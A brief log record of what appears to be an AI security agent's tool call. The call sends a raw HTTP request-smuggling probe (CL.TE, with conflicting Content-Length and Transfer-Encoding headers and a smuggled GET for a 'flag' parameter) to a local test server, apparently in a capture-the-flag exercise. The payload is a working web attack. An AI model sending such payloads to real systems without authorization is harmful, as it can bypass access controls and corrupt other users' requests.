# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 观察CL.TE变体是否产生解析差异","directly_call_identifier":"cl_te_smuggling_probe","directly_call_tool_name":"send_http_request_packet","directly_call_tool_params":{"context-line":5,"https":"no","match-request":"no","packet":"POST /post.php?id=EternalBlue HTTP/1.1\r\nHost: 127.0.0.1:32798\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /post.php?id=flag HTTP/1.1\r\nHost: 127.0.0.1:32798\r\n\r\n","redirect-times":0,"timeout-seconds":10}}
```

